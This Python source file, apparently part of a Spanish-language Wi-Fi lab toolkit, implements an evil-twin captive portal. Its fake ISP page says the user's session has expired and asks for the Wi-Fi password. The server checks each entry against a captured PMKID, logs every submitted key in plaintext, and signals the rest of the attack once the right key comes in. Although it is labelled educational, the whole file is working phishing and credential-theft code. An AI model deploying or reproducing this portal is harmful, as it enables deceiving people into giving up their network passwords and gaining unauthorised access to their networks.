#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# portal/server.py — Portal cautivo educativo del evil twin.
# Sirve una pagina GENERICA de "proveedor de internet / reconexion", recibe la
# clave que escribe la victima y la VERIFICA contra el PMKID real capturado.
# Asi aprendes el flujo completo sin depender de nadie.  Uso interno del lab.
import http.server, socketserver, urllib.parse, subprocess, glob, os, sys, html, datetime

PORT = int(os.environ.get("PORTAL_PORT","80"))
BSSID = os.environ.get("BSSID", "")
SSID  = os.environ.get("SSID", "WiFi")
CAPDIR= os.environ.get("CAP_DIR", os.path.expanduser("~/capturas"))
EXITO = os.environ.get("EVIL_EXITO", "")   # archivo-senal que se crea al acertar
# Ruta ABSOLUTA junto a este archivo: el portal corre como root (sudo) y "~"
# apuntaria a /root (inexistente) -> guardar la clave crasheaba el POST.
LOG   = os.path.join(os.path.dirname(os.path.abspath(__file__)), "capturadas.log")

# -- Portal realista estilo proveedor de Internet (marca GENERICA, no real) ---
PAGE = """<!doctype html><html lang=es><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1,maximum-scale=1">
<title>Reconexión WiFi</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;
background:linear-gradient(160deg,#eef2f7 0%,#dfe7f0 100%);color:#1f2d3d;min-height:100vh}}
.bar{{background:#fff;border-bottom:1px solid #e3e9f0;padding:14px 20px;display:flex;align-items:center;gap:10px}}
.bar svg{{width:26px;height:26px}}
.bar b{{font-size:15px;font-weight:600;color:#103a63;letter-spacing:.2px}}
.bar span{{margin-left:auto;font-size:12px;color:#8a97a6}}
.wrap{{max-width:400px;margin:0 auto;padding:34px 20px}}
.ico{{width:66px;height:66px;margin:0 auto 18px;border-radius:50%;background:#eaf1fb;
display:flex;align-items:center;justify-content:center}}
.ico svg{{width:34px;height:34px}}
.card{{background:#fff;border:1px solid #e6ecf3;border-radius:16px;
box-shadow:0 6px 24px rgba(16,58,99,.07);padding:26px 22px 22px}}
.status{{display:inline-flex;align-items:center;gap:7px;background:#fff4e5;color:#9a5b00;
font-size:12px;font-weight:600;padding:5px 11px;border-radius:20px;margin-bottom:14px}}
.dot{{width:7px;height:7px;border-radius:50%;background:#f5a623}}
h1{{font-size:20px;font-weight:650;text-align:center;margin-bottom:6px}}
.sub{{text-align:center;color:#5a6b7b;font-size:14px;line-height:1.5;margin-bottom:18px}}
label{{font-size:13px;font-weight:600;color:#3a4a5a;display:block;margin-bottom:6px}}
.net{{font-size:13px;color:#103a63;background:#f3f7fc;border:1px solid #e3ecf6;border-radius:9px;
padding:9px 12px;margin-bottom:16px;display:flex;align-items:center;gap:8px}}
input{{width:100%;padding:13px 14px;border:1px solid #cdd7e1;border-radius:10px;
font-size:16px;background:#fbfcfe;transition:border .15s}}
input:focus{{outline:none;border-color:#2f7fe0;background:#fff}}
button{{width:100%;margin-top:14px;padding:14px;border:0;border-radius:10px;
background:#1565d8;color:#fff;font-size:16px;font-weight:600;cursor:pointer}}
button:active{{background:#1150b0}}
.err{{background:#fdeceb;border:1px solid #f3b5b2;border-radius:10px;padding:11px 13px;
font-size:13px;color:#b42318;margin-bottom:14px;display:flex;align-items:center;gap:8px}}
.foot{{text-align:center;font-size:11px;color:#9aa7b4;margin-top:18px;line-height:1.6}}
.foot svg{{width:11px;height:11px;vertical-align:-1px;margin-right:3px}}
</style></head>
<body>
<div class=bar>
<svg viewBox="0 0 24 24" fill="none"><path d="M5 12.5a10 10 0 0114 0" stroke="#1565d8" stroke-width="2" stroke-linecap="round"/><path d="M8 15.5a6 6 0 018 0" stroke="#1565d8" stroke-width="2" stroke-linecap="round"/><circle cx="12" cy="19" r="1.6" fill="#1565d8"/></svg>
<b>Portal de Internet</b><span>es</span>
</div>
<div class=wrap>
<div class=ico>
<svg viewBox="0 0 24 24" fill="none"><path d="M3 9a13 13 0 0118 0M6 12.5a8.5 8.5 0 0112 0M9 16a4 4 0 016 0" stroke="#1565d8" stroke-width="2" stroke-linecap="round"/><circle cx="12" cy="19.5" r="1.4" fill="#1565d8"/></svg>
</div>
<div class=card>
<div style="text-align:center"><span class=status><span class=dot></span>Conexión interrumpida</span></div>
<h1>Reactiva tu conexión</h1>
<p class=sub>Tu sesión de red ha caducado. Por seguridad, vuelve a introducir la clave de tu red Wi-Fi para continuar navegando.</p>
{msg}
<div class=net>
<svg viewBox="0 0 24 24" width=15 height=15 fill="none"><rect x="5" y="10" width="14" height="10" rx="2" stroke="#103a63" stroke-width="1.6"/><path d="M8 10V7a4 4 0 018 0v3" stroke="#103a63" stroke-width="1.6"/></svg>
Red: <b style="margin-left:2px">{ssid}</b>
</div>
<form method=POST action=/>
<label for=pw>Contraseña Wi-Fi</label>
<input id=pw type=password name=pw placeholder="Introduce la clave de la red" autocomplete=off autofocus required>
<button>Reconectar ahora</button>
</form>
<div class=foot>
<svg viewBox="0 0 24 24" fill="none"><rect x="5" y="10" width="14" height="10" rx="2" stroke="#9aa7b4" stroke-width="2"/><path d="M8 10V7a4 4 0 018 0v3" stroke="#9aa7b4" stroke-width="2"/></svg>Conexión protegida · Portal de acceso<br>
<span style="opacity:.6">Laboratorio educativo — red propia</span>
</div>
</div>
</div></body></html>"""

OKPAGE = """<!doctype html><html lang=es><head><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1"><title>Conectado</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:linear-gradient(160deg,#eef2f7,#dfe7f0);
min-height:100vh;display:flex;align-items:center;justify-content:center;color:#1f2d3d}}
.b{{text-align:center;padding:30px}}.c{{width:72px;height:72px;margin:0 auto 20px;border-radius:50%;
background:#e6f6ec;display:flex;align-items:center;justify-content:center}}
h2{{font-size:21px;margin-bottom:8px}}p{{color:#5a6b7b;font-size:14px}}</style></head>
<body><div class=b>
<div class=c><svg viewBox="0 0 24 24" width=36 height=36 fill="none"><path d="M5 13l4 4 10-10" stroke="#1f9d55" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/></svg></div>
<h2>Conexión restablecida</h2>
<p>Tu acceso a Internet se ha reactivado correctamente.<br>Ya puedes cerrar esta ventana.</p>
</div></body></html>"""

def verificar(pw):
    # Usa verificar.py (PMKID en CPU) contra el .hc22000 mas reciente.
    hs = sorted(glob.glob(os.path.join(CAPDIR, "*.hc22000")), key=os.path.getmtime, reverse=True)
    if not hs: return None            # no hay captura: no se puede verificar
    try:
        r = subprocess.run(["python3", os.path.join(os.path.dirname(__file__),"verificar.py"), hs[0], pw],
                           capture_output=True, text=True, timeout=30)
        if r.stdout.startswith("MATCH"): return True
        if r.stdout.startswith("NO"):    return False
        return None
    except Exception: return None

def registra(pw, estado):
    with open(LOG,"a") as f:
        f.write(f"{datetime.datetime.now():%F %T}  red='{SSID}'  bssid='{BSSID}'  clave='{pw}'  -> {estado}\n")

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self,*a): pass
    def _send(self, body, code=200):
        self.send_response(code); self.send_header("Content-Type","text/html; charset=utf-8")
        self.send_header("Content-Length",str(len(body.encode()))); self.end_headers()
        self.wfile.write(body.encode())
    def do_GET(self):
        self._send(PAGE.format(ssid=html.escape(SSID), msg=""))
    def do_POST(self):
        n=int(self.headers.get("Content-Length",0)); data=self.rfile.read(n).decode()
        pw=urllib.parse.parse_qs(data).get("pw",[""])[0]
        res=verificar(pw)
        if res is True:
            registra(pw,"CORRECTA"); print(f"\033[1;32m[+] CLAVE CORRECTA de la red '{SSID}' capturada\033[0m", flush=True)
            self._send(OKPAGE)
            # Senal para que el script cierre el ataque (la victima se reconecta sola).
            if EXITO:
                try: open(EXITO,"w").close()
                except Exception: pass
        else:
            estado = "INCORRECTA" if res is False else "sin-verificar(no hay captura)"
            registra(pw,estado); print(f"\033[1;33m[!] intento en '{SSID}' -> {estado}\033[0m", flush=True)
            msg=('<div class=err><svg viewBox="0 0 24 24" width=15 height=15 fill="none">'
                 '<circle cx="12" cy="12" r="9" stroke="#b42318" stroke-width="1.8"/>'
                 '<path d="M12 7v6M12 16v.5" stroke="#b42318" stroke-width="1.8" stroke-linecap="round"/></svg>'
                 'La contraseña no es correcta. Inténtalo de nuevo.</div>') if res is False else ''
            self._send(PAGE.format(ssid=html.escape(SSID), msg=msg))

class Server(socketserver.ThreadingTCPServer):
    # Multihilo: iOS/Android abren varias conexiones a la vez al detectar el
    # portal. Un servidor de un solo hilo se bloquea; este atiende en paralelo.
    allow_reuse_address = True
    daemon_threads = True

def main():
    with Server(("",PORT), H) as s:
        print(f"[*] Portal MULTIHILO en :{PORT}  SSID={SSID}", flush=True)
        s.serve_forever()

if __name__ == "__main__":
    main()
